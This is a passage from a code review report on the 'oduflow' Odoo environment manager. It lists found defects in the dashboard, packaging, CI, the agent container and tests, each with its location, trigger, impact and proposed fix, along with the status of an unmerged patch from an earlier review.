    `stop_environment`, dashboard recreate and update) act on a live
    production through the `prod/<name>` alias of SRV-01; the fix for SRV-01
    and WEB-06 should be checked against every dev entry point, not only the
    ones listed there;
  - the staging-image ownership check is a raw
    `image.startswith(STAGING_REPOSITORY_PREFIX)`
    (`docker_ops/service_ops.py:130-132`, the prefix `oduflow-build/` is
    defined at `docker_ops/build_ops.py:76`), so a reference written with a
    registry host in front skips it (related to SRV-17); no concrete trigger
    was found;
  - whether Stack manifests let a user set container labels (relevant to
    DOCK-01);
  - the `users` GET handler on the scoped dashboard allowlist was not
    re-checked in the final pass.

## Baseline

Run at `d61d4c5` on macOS with Python 3.14.3, using the virtualenv of a
sibling worktree (this worktree has none; `pyproject.toml` puts this
worktree's `src` on the path, so the code under test is this commit).

| Check | Result |
|---|---|
| `ruff check src/oduflow tests` | Clean |
| `ruff format --check src/oduflow tests` | Clean (339 files) |
| `mypy src/oduflow` | Clean (110 source files) |
| `pytest` (unit tests only, the default) | 8 failed, 5988 passed, 3 skipped, 53 deselected |

All eight failures are platform-dependent and are described in TEST-01. CI
runs the suite on Ubuntu with Python 3.10 (`.github/workflows/tests.yml`);
the review did not run it there. Integration and heavyweight tests need an
enrolled disposable Docker engine and were not run.

## Known from the v1.89.0 review — fixes exist, never merged

An earlier review (v1.89.0, 2026-10-20) produced 15 findings. A later session
triaged them against v1.94.0 and wrote fixes, but the work was never committed:
it sits as an uncommitted 46-file patch (plus one untracked test file) in the
worktree `/Users/max/orca/workspaces/oduflow/Code-review-1.89.0`, whose HEAD is
`c5374067` (v1.94.0).

**14 of the 15 findings are still open at `d61d4c5`** (PRIOR-01 to PRIOR-13
and PRIOR-15; #14 is closed). The patch addresses 13 of them: ten
completely, PRIOR-04, PRIOR-05 and PRIOR-07 partially. PRIOR-13 has no patch
(deliberately deferred). For the 13, port the
existing patch instead of rewriting it: `git -C
/Users/max/orca/workspaces/oduflow/Code-review-1.89.0 diff -- <paths>`. The
source files it touches did not change between `c5374067` and `d61d4c5`, so it
applies cleanly except where noted. The patch has not been run against
`d61d4c5`; nothing below was executed, only read.

Verification status for this whole section: **Reported** (one reviewer re-read
the current code and the patch for every item).

### PRIOR-01 · P1 · A revoked environment token is re-adopted from a legacy container label

- **Where:** `src/oduflow/env_tokens.py:306-335` (`_label_fallback`), `:363-364`;
  `src/oduflow/docker_ops/env_ops.py:4325-4331` (`get_env_token`), `:4603-4613`
  (`recreate_environment`); `src/oduflow/docker_ops/build_ops.py:116-120`.
- **Trigger:** `delete_environment('foo')` revokes the registry record, but a
  container created before v1.89.0 (still carrying the `oduflow.mcp_token`
  label) survives, for example because its removal failed. A client replays
  the old Bearer token.
- **Impact:** `_label_fallback` finds the label, re-registers the revoked token
  and authorizes the request, even when the `adopt()` write itself failed. A
  later `create_environment('foo')` hands the old client scoped access to the
  new environment.
- **Fix:** stop reading the label at runtime; keep it only for migration 0012.
- **Patch:** complete. Touches `env_tokens.py`, `env_ops.py`, `build_ops.py`,
  `migrations.py` (docstring), `specs/0028`, `specs/0080`, and the tests that
  pin the fallback (`tests/conftest.py:73-80`, `test_env_tokens.py`,
  `test_recreate_access.py`, `test_scoped_access.py`, `test_image_builds.py`).
  `tests/test_scoped_access.py` gained one line since, so those hunks apply at
  +1 offset. Leftover: the `specs/0028` header still lists the label under
  `env_ops` key code.

### PRIOR-02 · P1 · `recreate_environment` destroys the environment's agent identity and data

- **Where:** `src/oduflow/docker_ops/env_ops.py:4435` (`_agent_remove_env`),
  `:4440-4443` (`agent_sessions.clear_session`), reached from `:4615`
  (`delete_environment(..., preserve_access=True)`).
- **Trigger:** Recreate an environment (dashboard button or the
  `recreate_environment` tool, documented as keeping the environment's
  identity) after signing an agent in for it.
- **Impact:** the per-environment uid is retired and its HOME removed: agent
  sign-ins, chat transcripts, the chat binding, and the agent checkout with any
  uncommitted work are lost. The replacement gets a new uid.
- **Fix:** separate the agent lifecycle for recreate from the one for final
  delete; on a failed recreate, retire the identity so a future environment of
  the same name does not inherit it.
- **Patch:** complete by reading. Side effects to decide on: running agent
  sessions are no longer killed during a recreate (previously `env-user.sh
  remove` ran `pkill -u <uid>`); no test covers a successful recreate end to
  end.
- **See also:** ENV-12 and ENV-13 are further defects of
  `recreate_environment` that the patch does not address; fix the three
  together.

### PRIOR-03 · P2 · One corrupt pin file turns every template sync into a recorded failure

- **Where:** `src/oduflow/template_sync.py:506` calls the strict
  `template_generations.collect(team)` (`template_generations.py:220-221`
  raises on a malformed `.template-generation.json`).
- **Impact:** the import and the environment refreshes already succeeded, but
  the sync is recorded as `failed` and the cron CLI exits 1 on every schedule.
- **Fix:** call the existing `collect_best_effort(team)`
  (`template_generations.py:234-239`).
- **Patch:** complete (one line plus a test).

### PRIOR-04 · P2 · `refresh_environment` cleanup masks the real error or fails a committed refresh

- **Where:** `src/oduflow/template_generations.py:560-569` (the `finally`
  block: `runner.remove`, `unmount`, `DROP DATABASE`, `rmtree`,
  `journal.unlink`).
- **Impact:** a cleanup failure replaces the original exception on the rollback
  path, or reports an already-committed refresh as failed (the sync is then
  recorded as `partial` although the environment is live on the new snapshot).
- **Patch:** partial. Each cleanup step is isolated and logged. Remaining gaps:
  1. A failed `DROP DATABASE` of `oduflow_previous_<token>` after commit is
     only logged, then the journal is removed. Nothing else references
     `oduflow_previous_` / `oduflow_sync_` databases, so a full copy of the
     environment database is orphaned with no retry and no mention in the sync
     result.
  2. A `runner.remove` failure sets `recovery_failed`, which keeps the journal;
     the environment is then blocked by `require_no_recovery`
     (`template_generations.py:242-247`) and team-wide generation GC stops
     (`collect` returns early at `:215-216`).

### PRIOR-05 · P2 · A cron file that cron will ignore is reported as installed

- **Where:** `src/oduflow/template_sync.py:204-212` (`save_config` checks only
  that the cron directory exists), `:274` (`cron_installed` is a bare
  `.exists()`), `:126-142` (`_cron_user` accepts a non-root native user).
- **Trigger:** a native install running as a non-root user with a
  group-writable `/etc/cron.d`.
- **Impact:** the UI shows the job as installed; cron rejects the file
  (`WRONG FILE OWNER`) and the schedule never fires.
- **Patch:** partial. Gaps: a wrong-owner file is reported as plain "not
  installed", indistinguishable from a missing file
  (`templates/dashboard.html:7025`); the new `geteuid() != 0` check is
  unconditional (Docker mode and a custom `cron_dir` included) and will break
  the integration test `tests/test_live_addons.py:259-271` for a non-root
  runner.

### PRIOR-06 · P2 · `rename_env` drops a displaced agent uid without queuing its cleanup

- **Where:** `src/oduflow/agent_uids.py:124-130`.
- **Impact:** when a stale uid already sits under the new name, its account,
  HOME and TMPDIR are never purged (`_agent_purge_removed` only walks
  `pending_removal`).
- **Patch:** complete for the reported case. Adjacent and **not** covered: the
  early return at `:127-128` (`if uid is None: return`) leaves a stale
  `envs[new_name]` in place when the renamed environment had no uid, so it
  inherits the stale uid on the next `allocate_uid`.

### PRIOR-07 · P2 · Template import holds the exclusive team lock for the whole download

- **Where:** MCP `src/oduflow/server.py:1763-1768`; CLI `server.py:7940`
  (`_cli_template_lock`); dashboard `src/oduflow/web_ui.py:3097-3118`
  (`team_wide=overwrite or refresh`).
- **Trigger:** an overwrite or refresh import of a large template (hours of
  S3 or local transfer).
- **Impact:** every environment operation in the team fails with `BusyError`
  for the whole transfer.
- **Fix:** keep the per-template lock for the whole import; take the team lock
  only around the swap (`_promote_and_reload`, including the database reload).
- **Patch:** partial. MCP and CLI are done. Gaps: `web_ui.py` is untouched, so
  the dashboard path still blocks the team; in the archive path a team-lock
  timeout (300 s) raises inside the `try` whose handler does
  `shutil.rmtree(staging)`, discarding the downloaded archive; an MCP overwrite
  no longer fails fast on a busy team (it downloads first, then waits).
  `web_ui.py` changed between the two commits, so the dashboard fix must be
  written against current code.

### PRIOR-08 · P2 · After a cluster PITR, productions restart one at a time behind health waits

- **Where:** `src/oduflow/backup_ops.py:1119-1129` (`_restart_stopped`) →
  `production_ops.start_production` → `_rejudge_unhealthy`
  (`docker_ops/production_ops.py:2987`, `:3008`).
- **Impact:** each production flagged unhealthy waits up to
  `prod_health_timeout` before the next one is even started, with the system
  lock held; the last production stays offline for minutes for no reason.
- **Patch:** complete (start all, then re-check health with bounded
  parallelism). The system lock is still held through the health waits.

### PRIOR-09 · P2 · Template re-sync orphans or skips newly entered S3 credentials

- **Where:** `src/oduflow/template_import.py:1227` and `:1368`
  (`store_source_secret` before `_promote_and_reload`), handlers at
  `:1242-1247` and `:1382-1389`; the `unchanged` early return at `:1321-1343`.
- **Impact:** a failed overwrite re-sync leaves a new managed secret that
  nothing references; a re-sync of an unchanged archive with a rotated key
  returns `unchanged` without storing it, so the next sync signs with the old
  key.
- **Patch:** complete, with side effects to resolve before merging:
  1. The new `ConflictError` in `resolve_source_credentials` also fires from
     the read-only bucket browser (`template_import.py:420-427`).
  2. Installs already hit by this bug hold an orphan `s3-template-<name>`;
     after the patch a raw-key re-sync of that template is refused until the
     orphan is deleted by hand, with no migration and no guidance in the
     message.
  3. A crash between the secret save and the metadata write recreates case 2.

### PRIOR-10 · P2 · The template-sync status probe contends the real template lock

- **Where:** `src/oduflow/template_sync.py:257-264` (`inspect_job` acquires
  the exclusive template key with a throwaway `LockManager`).
- **Impact:** while `status.json` says `running`, each dashboard poll briefly
  holds the template lock; a concurrent import, refresh or delete of that
  template is rejected with a spurious `BusyError`.
- **Patch:** complete (a dedicated `worker.lock`, probed with
  `LOCK_SH | LOCK_NB`).

### PRIOR-11 · P2 · A filestore file changing type mid-scan aborts the whole production backup

- **Where:** `src/oduflow/chunkstore/backup.py:563-565` (only
  `FileNotFoundError` is tolerated), `:259` (`open(path, "rb")`).
- **Impact:** a path replaced by a directory between the scan and the read
  raises `IsADirectoryError`; no revision is written for the production.
- **Patch:** complete as narrowed by the triage: vanished or non-regular paths
  are skipped at open time; `PermissionError` and read errors still abort,
  because skipping them would make an incomplete backup look successful.

### PRIOR-12 · P2 · Production `odoo.conf` (may hold `admin_passwd`) is briefly world-readable

- **Where:** `src/oduflow/extra_addons.py:2054-2057` (`open(..., "w")` then
  `chmod`); `src/oduflow/server.py:7531-7534` (`write_text` then `chmod`) and
  `:7513` (`shutil.copy2` backup).
- **Impact:** with umask 022, any local user on the host can read the master
  password during the window, and a pre-existing `0644` file keeps that mode
  until the `chmod`.
- **Patch:** complete; depends on PRIOR-U1.

### PRIOR-13 · P3 · The Odoo filestore mount path is a literal repeated at five sites

- **Where:** `src/oduflow/template_generations.py:287`;
  `docker_ops/production_ops.py:1527`; `docker_ops/env_ops.py:769`, `:832`,
  `:3217`.
- **Impact:** none today. If one literal changes, `refresh_environment`'s
  mount check stops matching and every refresh fails.
- **Patch:** none (deliberately deferred). Fix: one helper in `naming.py`.

### PRIOR-15 · P2 · The coder entrypoint reinstalls Claude Code `@latest` in place under live sessions

- **Where:** `docker/agent/entrypoint.sh:55-63`.
- **Impact:** on every container start a background `npm install -g` rewrites
  the shared prefix that running sessions execute from; a session opened
  mid-install can get `claude: not found` or a half-written package.
- **Patch:** complete for the in-place update (install into a release
  directory, verify both binaries, atomically switch a `current` symlink);
  version pinning is deliberately left alone. Bumps the coder image to 0.4.2.
  Check before merging: `chmod` calls are now unguarded under `set -euo
  pipefail`; `rm -rf "$prefix/bin" "$prefix/lib"` also removes anything else
  installed globally into the home volume; the script depends on
  `claude-agent-acp --version` exiting 0 (not verified against the published
  package); the header comments still describe the old layout; confirm the tag
  `oduist/oduflow-coder:0.4.2` does not already exist.

### Closed

- **#14** (conditional dict-splat for `runner` in `sanitizer.py`) is already
  fixed at `d61d4c5`.

### Other defects that the unmerged patch fixes

These were not among the 15 findings, but the patch addresses them and each
still exists at `d61d4c5`.

- **PRIOR-U1 · P2 · Predictable temp name in the private atomic writers.**
  `src/oduflow/fsutil.py:25-26` uses a fixed `<path>.tmp` opened with
  `O_CREAT | O_TRUNC` and no `O_EXCL`/`O_NOFOLLOW`. Two concurrent writers of
  the same path share one temp file, and a symlink planted at `<path>.tmp` is
  followed. The patch switches to `tempfile.mkstemp` in the target directory.
  It affects every caller of `atomic_write_private_text` /
  `atomic_write_private_json`. `tests/test_env_credentials.py:127` then
  asserts on a temp name that no longer exists.
- **PRIOR-U2 · P2 · `secrets.json` has no cross-process lock.**
  `src/oduflow/secret_store.py:158`, `:185`, `:241`, `:280` take only the
  process-local `keyed_mutex`, while the CLI and the cron worker also write
  the file (`template_import.py:229`): a lost update between the server and
  another process. The patch adds an `flock`; it is not re-entrant.
- **PRIOR-U3 · P2 · A raw S3 key silently overwrites an existing secret named
  `s3-template-<name>`.** `src/oduflow/template_import.py:191`, `:226-233`.
  The victim can be a user secret or the managed secret of a renamed template
  (`system_ops.py:7333` `rename_template` does not move it); deleting the
  first template later removes the secret the other depends on. See the
  side effects listed under PRIOR-09.
- **PRIOR-U4 · P2 · The chunkstore reads through a symlink or blocks on a
  FIFO swapped in after the scan.** `src/oduflow/chunkstore/backup.py:259`
  uses a plain `open()` after an `lstat`-based scan, as root on the host. The
  patch adds `O_NOFOLLOW | O_NONBLOCK` and an `fstat` regular-file check;
  `O_NOFOLLOW` covers only the last path component.
- **PRIOR-U5 · P3 · Region and credential metadata are dropped on a re-sync of
  an unchanged archive.** `src/oduflow/template_import.py:1321-1343`.

Porting note: the only textual conflict is `docs/changelog.md` (the patch's
`## Unreleased` block expects `## v1.94.0` on line 3; place it above
`## v1.95.0`). `docs/llms-full.txt` hunks apply with an offset.

## Dashboard — `src/oduflow/templates/dashboard.html`

The inline script (lines 3072–11774) and the body markup were read in full; the
CSS was scanned mechanically. No exploitable XSS or injection was found: every
HTML sink traced uses `esc`, `escAttr`, `escHtmlAttr` or `textContent`
correctly for its context. The project hard rules hold (no external assets,
all 37 `var(--*)` declared, no emoji affordances, `CHAT_V` used and bumped on
every change to the chat assets).

### UI-01 · P2 · Production Settings "Apply" re-sends every field from a stale form and reverts concurrent changes

- **Status:** Reported (the tail of `reconfigure_production` after line 2348
  was not read).
- **Where:** `dashboard.html:11272-11305` (`prodApplySettings`), form rendered
  once at `:11206-11254`, refresh suppression at `:10921-10925` and
  `:7640-7646`; server `web_ui.py:7214-7248`,
  `docker_ops/production_ops.py:2294-2348`.
- **Trigger:** the Settings form is open (it stops refreshing while a field is
  focused or edited). Meanwhile the MCP tool `reconfigure_production`, a stack
  apply, or another tab changes the branch or image. The operator edits one
  unrelated field and clicks "Apply — recreates container".
- **Impact:** the request carries `domain`, `extra_domains`, `odoo_image`,
  `repo_url`, `branch`, `git_user`, `extra_addons` and `server_mode` from the
  old snapshot. The server treats every non-empty value that differs from the
  record as a requested change, so the production container is recreated on
  the old image or branch and the other change is silently undone. The confirm
  dialog does not say which settings will change.
- **Fix:** send only fields whose value differs from the rendered
  `defaultValue` (as the code already does for `env_vars`), or return a record
  version and reject a stale reconfigure. Name the changed fields in the
  confirm dialog.

### UI-02 · P2 · Bulk selection can include an environment the operator did not pick, and the confirm dialog names only five

- **Status:** Reported, high confidence.
- **Where:** `dashboard.html:4138-4157` (`envSelectClick`), `:3161`
  (`_lastSelectIdx`), `:4179-4183` (`_bulkNames`), `:4209-4232` (`bulkStop`,
  `bulkDelete`); rule at `DESIGN.md:389-390`.
- **Trigger:** (a) tick a card, a poll re-renders a list whose order or length
  changed, then shift-click another card: the range is computed from a stale
  numeric index over the new list. (b) select more than five environments and
  click "Delete selected".
- **Impact:** a bulk delete (container, database, workspace) can include an
  environment that was not chosen, and the dialog reads "a, b, c, d, e and N
  more" although DESIGN.md requires that the dialog name every affected
  branch. Protected environments are skipped, which limits but does not remove
  the risk.
- **Fix:** store the shift anchor as an environment name and resolve its index
  at click time; list every selected name in the confirm dialog.

### UI-03 · P2 · `escAttr` is used for plain HTML attribute values and corrupts `'` and `\`

- **Status:** Reported, high confidence.
- **Where:** `dashboard.html:4362-4370` (helper); misuse at `:4734` (Connect As
  option value), `:7275`, `:7356`, `:9427`, `:9547` (git branch values),
  `:11751` (health tooltip), `:10058` (credential status id, looked up
  unescaped at `:10236`).
- **Trigger:** an Odoo user whose login contains an apostrophe or backslash
  (`o'brien@example.com`, `CORP\jsmith`), or an extra-addons branch such as
  `fix/don't-crash`.
- **Impact:** `escAttr` adds JavaScript-string backslashes, which HTML
  attributes do not interpret, so the mangled value is sent to the server.
  Connect As fails with "User 'o\'brien@example.com' not found"; a mangled
  branch name is sent as the branch to mount or download. Not an XSS.
- **Fix:** use `escHtmlAttr` for every attribute that is not a JavaScript
  string; keep `escAttr` only inside `on*="fn('…')"`. The file already states
  this rule at `:11216-11217`.

### UI-04 · P2 · A late response overwrites a modal that now shows a different target

- **Status:** Reported, high confidence.
- **Where:** `dashboard.html:5481-5505` (`fetchLogs`), `:4495-4522`
  (`openMcpAccess`), `:4763-4787` (`openConnect`), `:4809-4825`
  (`loadEnvironments`).
- **Trigger:** open Logs (or MCP Access, or Connect As) for A, close it, open
  it for B; B's response arrives first and A's later.
- **Impact:** "MCP Access — B" shows A's URL and secret key (an agent given
  them then works on A); "Logs — B" shows A's lines; Connect As for B lists
  A's users.
- **Fix:** a per-modal request counter checked after each `await` (the pattern
  already used by `_shareRequestGeneration`, `_updateEnvSeq`, `_updateSvcSeq`,
  `_upgradeModulesRequest`), or an `AbortController` aborted on reopen and
  close.

### UI-05 · P3 · A failed asset load is cached forever

- **Status:** Reported, high confidence.
- **Where:** `dashboard.html:10584-10604` (`ensureXterm`), `:10611-10636`
  (`ensureChatAssets`).
- **Trigger:** the first open of a terminal or of Agent Chat coincides with one
  failed `/static/*.js` request (server restart, self-update, network blip).
- **Impact:** the rejected promise stays cached; Console, SQL, Shell, Agent CLI
  and Chat stay broken in that tab until a manual reload.
- **Fix:** reset the cached promise to `null` in a `.catch` and rethrow; remove
  the failed `<script>` element before retrying.

### UI-06 · P3 · "Refresh from S3" ignores a failed refresh and re-shows the cached snapshot list

- **Status:** Reported, high confidence.
- **Where:** `dashboard.html:11334-11339` (`prodRefreshSnapshots`); server
  `web_ui.py:7447-7463`, `backup_ops.py:332-346`.
- **Impact:** with S3 unreachable, the response is never inspected and the
  list is reloaded from the local cache, so the operator chooses a restore
  point from a list that may be stale, with no error shown.
- **Fix:** read the result with `readResult` and surface `data.error`.

## Packaging, images, CI, agent-facing content

### INFRA-01 · P1 · A manual image build ships private working-tree files into the public image

- **Status:** Verified (mechanics). Whether a published image was ever built
  from a dirty tree is unknown.
- **Where:** `Dockerfile:26` (`COPY . .`); `.dockerignore:1-14`;
  `.gitignore:26,60-61,71-72`; the manual fallback in `AGENTS.md`
  ("Publishing Docker Image").
- **Trigger:** someone runs the documented fallback
  (`docker build … . && docker push`) from a working tree that holds
  git-ignored private files.
- **Impact:** `.dockerignore` excludes only `*.pem` among the private paths, so
  `.env*`, `generate_license.py`, `run.sh`, `oduflow_data_*/` (a full data
  directory) and `.claude/` are copied into `/app` of the public
  `oduist/oduflow` image. The CI build uses a clean checkout and is not
  affected, but it still ships tracked `tmp/new-ui/`, `specs/` and
  `.impeccable/` into `/app`.
- **Fix:** copy only what the build needs (`pyproject.toml`, `README.md`,
  licence files, `src/`), or turn `.dockerignore` into an allowlist. Audit old
  tags: no CI publisher existed before `2d5276c` (2026-07-02), and there was
  no `.dockerignore` at all before `24f653a` (v1.15.1), so `*.pem` was not
  excluded then either.

### INFRA-02 · P2 · Git credential changes never reach the agent container

- **Status:** Reported, high confidence.
- **Where:** `docker_ops/env_ops.py:3657-3683` (`_agent_config_hash` records
  only `has_git_credentials`, a bool), `:3811-3832`, `:3741-3744` (copied at
  container creation only); `docker/agent/env-user.sh:184-193`;
  `web_ui.py:5451-5466`, `:5494-5501` (credential add and delete handlers).
- **Trigger:** the agent container already exists; the team adds a credential
  for a second git host, rotates a token, or deletes one.
- **Impact:** only the host store changes. `/home/agent/.git-credentials` and
  every environment's private copy stay stale until the container is recreated
  for an unrelated reason. Agent clone and push for the new host fail; a
  rotated token gets 401; a deleted credential stays usable inside the
  container. `docker/agent/seed-home.sh:6-7` promises the opposite.
- **Fix:** include a digest of the store in the config hash (as is done for
  the SSH key fingerprint), or re-copy and run `env-user.sh sync` on every
  credential change; remove the volume copy when the host store is gone.

### INFRA-03 · P2 · `clone-env.sh` refresh moves the branch to origin and drops unpushed commits

- **Status:** Verified.
- **Where:** `docker/agent/clone-env.sh:53-66`; callers
  `docker_ops/env_ops.py:7214` (rename), `:6430` (branch switch),
  `web_ui.py:6436`, `:6655` (console and chat heal).
- **Trigger:** the agent has committed but not pushed (clean tree), then the
  environment is renamed, or a console is opened after a failed identity sync.
- **Impact:** `git checkout -B "$BRANCH" "origin/$BRANCH"` runs because the
  tree is clean ("nothing to lose"); the agent's commits survive only in the
  reflog and nothing reports it.
- **Fix:** fast-forward only, or skip and warn when
  `git rev-list origin/$BRANCH..HEAD` is non-empty.
- **Note:** changes under `docker/agent/` require a coder version bump.

### INFRA-04 · P2 · `clone-env.sh` overwrites generated config instead of merging, and its warning is never shown

- **Status:** Reported (high for `.mcp.json`; medium for the Codex part).
- **Where:** `docker/agent/clone-env.sh:54-60`, `:79-89`;
  `docker_ops/env_ops.py:3934-3951` (`_agent_exec` logs output only on a
  non-zero exit); `docker/agent/seed-home.sh:147-156`.
- **Impact:**
  - If the repository tracks a root `.mcp.json`, the generated file replaces
    it, the tree is permanently dirty, every later refresh takes the "leave
    as-is" branch, and after `switch_branch` the agent checkout stays on the
    old branch. `.git/info/exclude` does not apply to tracked files, so
    `git add -A` pushes the generated file over the repository's own.
  - The "NOT synced" warning goes to stderr with exit 0 and is never logged.
  - User-added MCP servers in the checkout's `.mcp.json` are dropped on every
    run, although `refresh_agent_mcp_config` (`env_ops.py:3563`) preserves
    them. `$CODEX_HOME/config.toml` is rewritten on every provision.
- **Fix:** merge only the generated keys; detect a tracked `.mcp.json`; log the
  script's stderr on success or give "not synced" its own exit code.

### INFRA-05 · P2 · `get_agent_instructions` on a scoped endpoint reveals other environments and prescribes denied tools

- **Status:** Verified (the preface code); the middleware claim is Reported.
- **Where:** `src/oduflow/server.py:1911-1929`;
  `src/oduflow/scoped_access.py:55-99`;
  `templates/agent_guides/agent_instructions.md:23-36`, `:41-53`, `:95-101`,
  `:239-244`.
- **Trigger:** the holder of environment A's scoped token calls
  `get_agent_instructions` while the team has a live-mounted environment B.
- **Impact:** the reply names B and its host path (spec 0028 denies listing
  other environments on this endpoint), tells A's agent to edit mounted
  folders directly (wrong for A), and directs it to `create_environment`,
  `switch_branch`, `delete_environment`, `list_environments` and
  `recreate_environment`, all of which are refused on that endpoint.
- **Fix:** in scoped mode compute the preface from the scoped environment only
  and serve a guide variant without lifecycle steps.
- **Addendum (second reviewer).** Confirmed independently:
  `server.py:1914-1925` lists every live-mounted environment of the team
  with its absolute host path.

### INFRA-06 · P2 · The agent guide names `protect_environment`, which is not an MCP tool

- **Status:** Verified.
- **Where:** `templates/agent_guides/agent_instructions.md:92-93`;
  `docs/environments.md:509`. `env_ops.protect_environment`
  (`env_ops.py:4261`) is reachable only through REST (`web_ui.py:5701`).
- **Impact:** an agent following the guide cannot keep an environment off the
  auto-stop and auto-delete clock. `tests/test_documentation_sync.py` checks
  tool-to-docs only, so it cannot catch this direction.
- **Fix:** add the MCP tool (and decide on the scoped allowlist), or reword
  both places to refer to the dashboard action.

### INFRA-07 · P2 · Runtime imports depend on undeclared, unbounded transitive dependencies; no lockfile

- **Status:** Reported, medium confidence (no specific breaking release
  identified).
- **Where:** `pyproject.toml:13-35`; `src/oduflow/oauth_provider.py:36-47`,
  `:59-64` (imports `mcp.server.transport_security`,
  `mcp.server.auth.handlers.*`, `...middleware.client_auth`);
  `src/oduflow/web_ui.py:27` (Starlette); `Dockerfile:23-27`; `.gitignore:69`
  (`uv.lock` untracked).
- **Impact:** only `fastmcp` is pinned. `mcp`, `starlette`, `uvicorn`,
  `authlib` and `anyio` are imported directly but not declared; `mcp` allows
  any Starlette. A new upstream release can break OAuth or the dashboard on
  fresh installs and new images with no Oduflow change, and the released image
  can differ from what CI tested.
- **Fix:** declare direct imports with bounds; build the image and run CI from
  one committed lock or constraints file.

### INFRA-08 · P3 · CI can publish from unmerged refs and runs third-party actions on mutable refs

- **Status:** Reported, high confidence.
- **Where:** `.github/workflows/publish-coder.yml:12-18`, `:30`, `:46-52`,
  `:76`; `docs.yml:11`, `:14-15`, `:40`; `publish.yml:29`; `docker.yml:11-35`;
  `tests.yml`.
- **Impact:** `workflow_dispatch` on a feature branch can give an unmerged
  coder image an immutable `:<version>` tag (main's later publish then fails
  as "already exists") or put unmerged docs live, both against the AGENTS.md
  rule. Actions referenced by tag or branch (`pypa/gh-action-pypi-publish@release/v1`,
  `docker/login-action@v3`) run with `DOCKERHUB_TOKEN` or PyPI
  `id-token: write`. `tests.yml`, `docker.yml` and `publish-coder.yml` have no
  `permissions:` block. A release can ship a server pinned to a coder tag that
  was never published.
- **Fix:** guard publish jobs on `refs/heads/main`; pin actions to commit SHAs;
  add `permissions: contents: read`; add release pre-checks (tag equals the
  `pyproject` version; `DEFAULT_AGENT_IMAGE` exists on Docker Hub).

### INFRA-09 · P3 · CI tests a different interpreter and dependency set than the shipped artifacts

- **Status:** Reported (high for the configuration facts; the sdist contents
  rest on hatch's default and were not built).
- **Where:** `.github/workflows/tests.yml:23`, `:44`, `:46-50`, `:64` (Python
  3.10, `pip install -r requirements.txt`, package never installed);
  `Dockerfile:1` (`python:3.12-slim`); `requirements.txt:5-7`
  (`python-dotenv`, `setuptools`, `fastapi` have zero imports in
  `src/oduflow`; `httpx` and `tomli` are missing); `pyproject.toml:59-60` (no
  sdist target).
- **Impact:** CI can be green while `pip install oduflow` is broken; the
  `tomllib` branch (`config_store.py:61`) used by the 3.12 image never runs in
  CI; the PyPI sdist carries `tests/`, `docs/`, `specs/`, `tmp/new-ui/`,
  `.impeccable/` and `.hoplite/`.
- **Fix:** test the installed package on 3.10 and 3.12; generate
  `requirements.txt` from `pyproject.toml` or drop it; put pinned `pytest` in
  the `dev` extra; add an sdist `include`.

### INFRA-10 · P3 · Coder image build inputs are unpinned despite the immutable-image contract

- **Status:** Reported, high confidence.
- **Where:** `docker/agent/Dockerfile:33`, `:65-71`, `:76`, `:103-108`
  (`ruff` and `opencode-ai` unpinned; base image by tag; the GitHub CLI
  keyring is fetched with no fingerprint check).
- **Impact:** any `CODER_VERSION` bump silently takes whatever OpenCode, ruff,
  gh, Chromium and base image are current that day; the build is not
  reproducible.
- **Fix:** pin `opencode-ai` and `ruff` like the Codex packages, pin the base
  image by digest, verify the keyring checksum.

### INFRA-11 · P3 · Root helpers in the coder image resolve commands through an agent-writable PATH entry

- **Status:** Reported, medium confidence; needs a compromise of the shared
  `agent` uid.
- **Where:** `docker/agent/Dockerfile:127` (`PATH` starts with
  `/home/agent/.npm-global/bin`); `docker/agent/env-user.sh:1`
  (`#!/usr/bin/env bash`) and its bare commands; `entrypoint.sh:61`;
  `docker_ops/env_ops.py:3721-3759`, `:4163-4174`.
- **Impact:** a package installed into the npm prefix that ships a bin named
  `bash`, `sh`, `id`, `chown`, `install`, `find` or `rm` runs as container
  root in the next `env-user.sh` call and in the root init container that has
  the host credential store mounted, defeating the per-uid isolation of spec
  0079.
- **Fix:** set a fixed system `PATH` at the top of root-run scripts and in
  root exec calls, use `#!/bin/bash`, move the npm prefix to the end of
  `PATH`.

### INFRA-12 · P3 · `AGENTS.md` instructions that do not match the repository

- **Status:** Reported, high confidence.
- **Where:** `AGENTS.md:62` (`pytest tests/test_naming.py::test_slugify_branch`
  does not exist; the real node is `::TestSlugifyBranch::test_simple`);
  `AGENTS.md:116` (`@with_branch_lock` does not exist; the decorators are
  `with_env_lock`, `with_key_lock`, `with_prod_lock`, `with_team_lock`,
  `server.py:495`); `AGENTS.md:66` (the Commands block offers
  `mkdocs gh-deploy --force`, which the same file forbids from a working
  branch).
- **Fix:** correct the node id and decorator names; replace the deploy command
  with `mkdocs build` or `mkdocs serve`.

### INFRA-13 · P3 · The Odoo 19 guide omits changes that the Odoo 20 guide attributes to 19

- **Status:** Needs confirmation (a contradiction between two bundled guides,
  not checked against Odoo).
- **Where:** `templates/agent_guides/odoo_20_guide.md:79-80`, `:87-88` say
  `_sql_constraints` is ignored with a warning "as in 19" and that
  `self._cr`, `self._uid`, `self._context` are deprecated "since 19";
  `odoo_19_guide.md` mentions neither.
- **Fix:** add both items to the 19 guide, or correct the 20 guide.

### INFRA-14 · P3 · Tracked files that do not belong in the repository

- **Status:** Reported, high confidence that nothing references them.
- **Where:** `tmp/new-ui/` (42 files: static mockups and PNG previews of the
  dashboard redesign; they load Google Fonts, and `template-import.html` and
  `productions.html` contain a deployment hostname in mock data);
  `host_mode_ui_changes.md` (an already-applied change plan);
  `.hoplite/settings.json` (launcher config for an external preview tool);
  `.impeccable/` (design-tool state).
- **Impact:** about 3 MB of dead files in the repo, in the image's `/app` and
  in the sdist.
- **Fix:** remove them or move the mockups out of the repository; scrub the
  hostname.

## Test suite portability

### TEST-01 · P3 · Eight unit tests fail outside the CI platform (macOS, Python 3.14)

- **Status:** Verified (observed in the baseline run; see "Baseline").
- **Where:**
  - `tests/test_odoo_manager.py:3400` — `side_effect=lambda p: ".protected" not in p`
    raises `TypeError` because Python 3.14's `Path.exists()` passes a
    `PosixPath` into the patched `os.path.exists`. The unmerged prior-review
    patch already contains this fix.
  - `tests/test_wal_monitor.py::test_archive_wrapper_never_acknowledges_failure`
    (two parameters), `tests/test_wal_preflight.py::test_sampling_survives_segments_vanishing_mid_scan`,
    `tests/test_walg.py::TestStorageDiagnostics::test_timeout_terminates_unresponsive_command`
    — run the bundled shell scripts with the host's tools and assume GNU
    `df -B` and `timeout` semantics.
  - `tests/test_self_update.py::TestDetectInstall::test_unwritable_site_packages_refused`
    and `::test_plain_pip_install_upgrades_via_pip` — assume a pip-managed
    virtualenv (they fail in a uv-created one).
